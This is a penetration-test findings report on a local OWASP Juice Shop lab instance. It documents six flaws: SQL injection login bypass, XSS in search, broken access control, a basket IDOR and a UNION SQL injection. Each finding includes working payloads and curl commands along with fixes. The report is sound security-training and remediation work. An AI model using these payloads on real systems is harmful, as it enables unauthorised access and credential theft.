# Findings

Each weakness I found in the local Juice Shop (v20.5.0), how I exploited it, how bad it is, and how I'd fix it. Everything was done against http://localhost:3000 on my own laptop.

CVSS scores are CVSS v3.1. I link each finding to the 2021 OWASP Top 10.

| # | Weakness | OWASP Top 10 | CVSS | Severity |
|---|---|---|---|---|
| F-01 | SQL injection in login lets me sign in as admin | A03:2021 Injection | 9.8 | Critical |
| F-02 | Reflected/DOM XSS in the product search | A03:2021 Injection | 6.1 | Medium |
| F-03 | Any logged-in user can list every user via `GET /api/Users` | A01:2021 Broken Access Control | 6.5 | Medium |
| F-04 | Basket IDOR: read any user's basket via `GET /rest/basket/{id}` | A01:2021 Broken Access Control | 4.3 | Medium |
| F-05 | Admin area is gated only by a client-side route guard | A01:2021 Broken Access Control | 7.1 | High |
| F-06 | UNION SQL injection in product search reads the whole database | A03:2021 Injection | 7.5 | High |

---

## F-01 — SQL injection in the login form (admin takeover)

**OWASP:** A03:2021 – Injection
**CVSS v3.1:** 9.8 (Critical) — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`
**Where:** `POST /rest/user/login`, server code in `routes/login.ts`

### What's wrong
The login query is built by pasting the email straight into a SQL string:

```ts
models.sequelize.query(
  `SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL`,
  { model: UserModel, plain: true }
)
```

Whatever I type in the email field becomes part of the query. So I can end the string early and comment out the password check.

### How I exploited it
In the login form I put this in the email box and anything in the password box:

```
email:    ' OR 1=1--
password: anything
```

The query the server runs becomes:

```sql
SELECT * FROM Users WHERE email = '' OR 1=1--' AND password = '...' AND deletedAt IS NULL
```

`-- ` comments out the rest, so the `AND password` check is gone. `OR 1=1` matches every row. Because the code uses `{ plain: true }` it takes the **first** user, which is `admin@juice-sh.op`. I'm logged in as admin with a valid token.

Same thing from the command line (this is what `scripts/exploit-login-sqli.sh` does):

```bash
curl -s http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  --data '{"email":"'\'' OR 1=1--","password":"x"}'
```

A JSON response with an `authentication.token` and `umail: admin@juice-sh.op` means it worked. An `Invalid email or password` means it didn't.

**Evidence to capture:** screenshot of being logged in as admin, and the curl response showing the token. Save under `reports/`.

### Why it matters
No account, no password, straight to the admin user. From there an attacker reads and changes every other user's data and reaches the admin area (see Day 3). This is about as bad as it gets, which is why it scores 9.8.

### Fix
Never build SQL by string concatenation. Let the database driver handle the value as data, not code. With Sequelize, use the model finder or bound parameters:

```ts
// safe: email is passed as a parameter, not pasted into the SQL text
const user = await UserModel.findOne({
  where: { email: req.body.email, deletedAt: null }
})
if (!user || user.password !== security.hash(req.body.password)) {
  return res.status(401).send(res.__('Invalid email or password.'))
}
```

Passwords should also be checked with a slow salted hash (bcrypt/argon2), not the app's fast `hash()`. Defense in depth: input validation on the email field, rate limiting and lockout on the login route.

---

## F-02 — Cross-site scripting in the product search

**OWASP:** A03:2021 – Injection (XSS)
**CVSS v3.1:** 6.1 (Medium) — `AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
**Where:** search box / `#/search?q=...`, frontend code in `frontend/src/app/search-result/search-result.component.ts`

### What's wrong
The search term from the URL is marked as trusted HTML before it's shown:

```ts
this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
```

`bypassSecurityTrustHtml` tells Angular "don't escape this, it's safe." It isn't — it's whatever I put in the `q` parameter. So any HTML or script I send is rendered as real markup in the page.

### How I exploited it
I searched for this (or opened the URL directly):

```
http://localhost:3000/#/search?q=<iframe src="javascript:alert(`xss`)">
```

The page drops that `<iframe>` into the DOM and the `javascript:` runs, popping an alert. Swap the alert for something real and it runs in the victim's browser: steal their token from local storage, act as them, or fake a login box.

**Evidence to capture:** screenshot of the alert box over the Juice Shop search results page. Save under `reports/`.

### Why it matters
It's one step below the SQLi: the attacker needs the victim to open a crafted link (that's the `UI:R` in the score), and the code runs in the victim's browser rather than on the server (that's why scope is `C` / changed). Realistic damage is session theft and impersonation, so I scored confidentiality and integrity as Low and left availability at None — 6.1.

### Fix
Don't bypass the sanitizer on user input. Let Angular escape it with normal interpolation, which treats it as text:

```html
<!-- template: Angular escapes this automatically -->
<h3>Search Results - {{ searchValue }}</h3>
```

```ts
// just store the string; no bypassSecurityTrustHtml
this.searchValue = queryParam
```

If some HTML really has to be rendered, sanitize it instead of trusting it:

```ts
this.searchValue = this.sanitizer.sanitize(SecurityContext.HTML, queryParam) ?? ''
```

Defense in depth: a `Content-Security-Policy` header that blocks inline script, so even a missed injection can't execute.

---

## F-03 — Any logged-in user can list every user (`GET /api/Users`)

**OWASP:** A01:2021 – Broken Access Control
**CVSS v3.1:** 6.5 (Medium) — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
**Where:** `GET /api/Users`, route wiring in `server.ts`

### What's wrong
The users endpoint is protected like this:

```ts
app.get('/api/Users', security.isAuthorized())
```

`isAuthorized()` only checks that the request carries a valid login token. It does **not** check that the user is an admin. So any registered customer can call this and get the whole user table back — every email and every password hash.

### How I exploited it
Log in as a normal user (register one, or use the F-01 bypass), grab the token, then:

```bash
curl -s http://localhost:3000/api/Users -H "Authorization: Bearer $TOKEN" | head -c 600
```

The response lists all users with their `email` and `password` fields. The passwords are MD5 hashes (see `lib/insecurity.ts`: `hash = md5`), which crack in seconds with a wordlist. So this isn't just "names leaked" — it's every account's credentials.

**Evidence to capture:** the JSON response showing more than one user, with email and password-hash fields. Save under `reports/`.

### Why it matters
A regular customer should only ever see their own account. Here anyone who can log in reads everyone's data, and weak hashing turns that into full account takeover. Authenticated but no admin role needed, read-only, high confidentiality impact — 6.5.

### Fix
Check the role on the server, not just that someone is logged in. The endpoint should require an admin:

```ts
// only admins may list users
app.get('/api/Users', security.isAuthorized(), security.denyUnlessRole('admin'))
```

Better still, don't expose a raw "list all users" endpoint to the product at all, and never return the password field from the API. Store passwords with bcrypt/argon2, not MD5.

---

## F-04 — Basket IDOR: read any user's basket (`GET /rest/basket/{id}`)

**OWASP:** A01:2021 – Broken Access Control
**CVSS v3.1:** 4.3 (Medium) — `AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N`
**Where:** `GET /rest/basket/:id`, server code in `routes/basket.ts`

### What's wrong
The handler looks the basket up by the id in the URL and returns it, with no check that the basket belongs to the person asking:

```ts
const id = req.params.id
const basket = await BasketModel.findOne({ where: { id }, include: [...] })
res.json(utils.queryResultToJson(basket))
```

The route requires a login (`app.use('/rest/basket/:id', security.isAuthorized())`), but a login isn't ownership. This is an Insecure Direct Object Reference: the id is a straight database key an attacker can change.

### How I exploited it
Logged in as my own user, my basket is say id 6. I just ask for a different number:

```bash
curl -s http://localhost:3000/rest/basket/1 -H "Authorization: Bearer $TOKEN"
```

I get basket 1 back — someone else's basket — even though it isn't mine. Walking the ids reveals what other customers are buying.

**Evidence to capture:** my own basket id from the app, then a response for a different id that isn't mine. Save under `reports/`.

### Why it matters
It leaks other customers' activity. Lower impact than the user dump (a basket is just products, so confidentiality is Low and there's no write), which is why it's 4.3 rather than higher — but it's the same root cause as F-03 and a textbook IDOR.

### Fix
Compare the basket's owner to the logged-in user, server-side:

```ts
const basket = await BasketModel.findOne({ where: { id } })
if (!basket || basket.UserId !== req.user.id) {
  return res.status(403).json({ error: 'Forbidden' })
}
```

The general rule: every request that names an object by id must prove the caller is allowed that specific object, not just that they're logged in.

---

## F-05 — The admin area is gated only in the browser

**OWASP:** A01:2021 – Broken Access Control
**CVSS v3.1:** 7.1 (High) — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N`
**Where:** `#/administration` route, guard in `frontend/src/app/app.guard.ts`

### What's wrong
Access to the admin page is decided by an Angular route guard that reads the JWT and checks the role **in the browser**:

```ts
canActivate () {
  const payload = this.loginGuard.tokenDecode()   // decodes the token client-side
  if (payload?.data && payload.data.role === roles.admin) {
    return true
  }
  ...
}
```

A guard that runs on the client is a UI convenience, not a security control. The browser is the attacker's machine. The only thing that actually protects admin data is whether the server enforces the role on each endpoint — and as F-03 shows, it often doesn't.

### How I exploited it
Two ways, and both are the same lesson:

1. **Skip the UI entirely.** The admin screen just calls `GET /api/Users` and the feedback endpoints. As F-03 showed, a non-admin token is enough to hit those directly with curl. The "admin only" page is decoration.
2. **Reach the page in the browser.** Because the decision is client-side, a user who tampers with the front-end state (or whose token carries the role) loads `#/administration` and sees the user list and all feedback, including the ability to delete feedback.

**Evidence to capture:** the `#/administration` page rendered with the user list / feedback visible, and/or the direct API calls from F-03 working with a non-admin token. Save under `reports/`.

### Why it matters
This is the "admin area" half of Day 3: the app trusts the client to enforce who is an admin. It exposes the full user list (high confidentiality) and lets feedback be deleted (low integrity) — 7.1. It shares a root cause with F-03: authorization has to live on the server.

### Fix
Keep the client guard for UX if you like, but enforce the real check server-side on every admin endpoint with a role middleware (see F-03's `denyUnlessRole('admin')`). Put the role in the token at login, verify the token's signature on the server, and read the role from the verified token — never from anything the browser can set.

---

## F-06 — UNION SQL injection in product search reads the whole database

**OWASP:** A03:2021 – Injection
**CVSS v3.1:** 7.5 (High) — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
**Where:** `GET /rest/products/search?q=...`, server code in `routes/search.ts`

### What's wrong
This is the server-side injection I flagged on Day 2. The search term is pasted straight into the SQL text:

```ts
models.sequelize.query(
  `SELECT * FROM Products WHERE ((name LIKE '%${criteria}%' OR description LIKE '%${criteria}%') AND deletedAt IS NULL) ORDER BY name`
)
```

Because the query runs a raw `SELECT`, I can bolt a `UNION SELECT` onto it and read any table, not just products. No login needed — search is public.

### How I exploited it
A UNION injection that returns rows from the Users table through the product search. The columns have to line up with the products query, so the payload pads the right number of columns and pulls `email` and `password`:

```
http://localhost:3000/rest/products/search?q=qwert%27))%20UNION%20SELECT%20id,email,password,4,5,6,7,8,9,10%20FROM%20Users--
```

The response comes back with user emails and MD5 password hashes in place of product fields. (Exact column count can shift between Juice Shop versions; if it errors, add or drop a trailing number until the counts match.)

**Evidence to capture:** the search response containing user emails / password hashes. Save under `reports/`.

### Why it matters
Unauthenticated, low effort, and it dumps the entire database including credentials — that's why it's 7.5 even though it's read-only. It's the same bug class as F-01 (string-built SQL) in a different place, which makes the fix a one-liner pattern applied everywhere.

### Fix
Same as F-01 — never concatenate input into SQL. Use a bound parameter:

```ts
models.sequelize.query(
  'SELECT * FROM Products WHERE (name LIKE :q OR description LIKE :q) AND deletedAt IS NULL ORDER BY name',
  { replacements: { q: `%${criteria}%` }, type: QueryTypes.SELECT }
)
```

The `:q` value is sent to the database as data, so a `UNION SELECT` in it is treated as a literal search string, not as SQL.
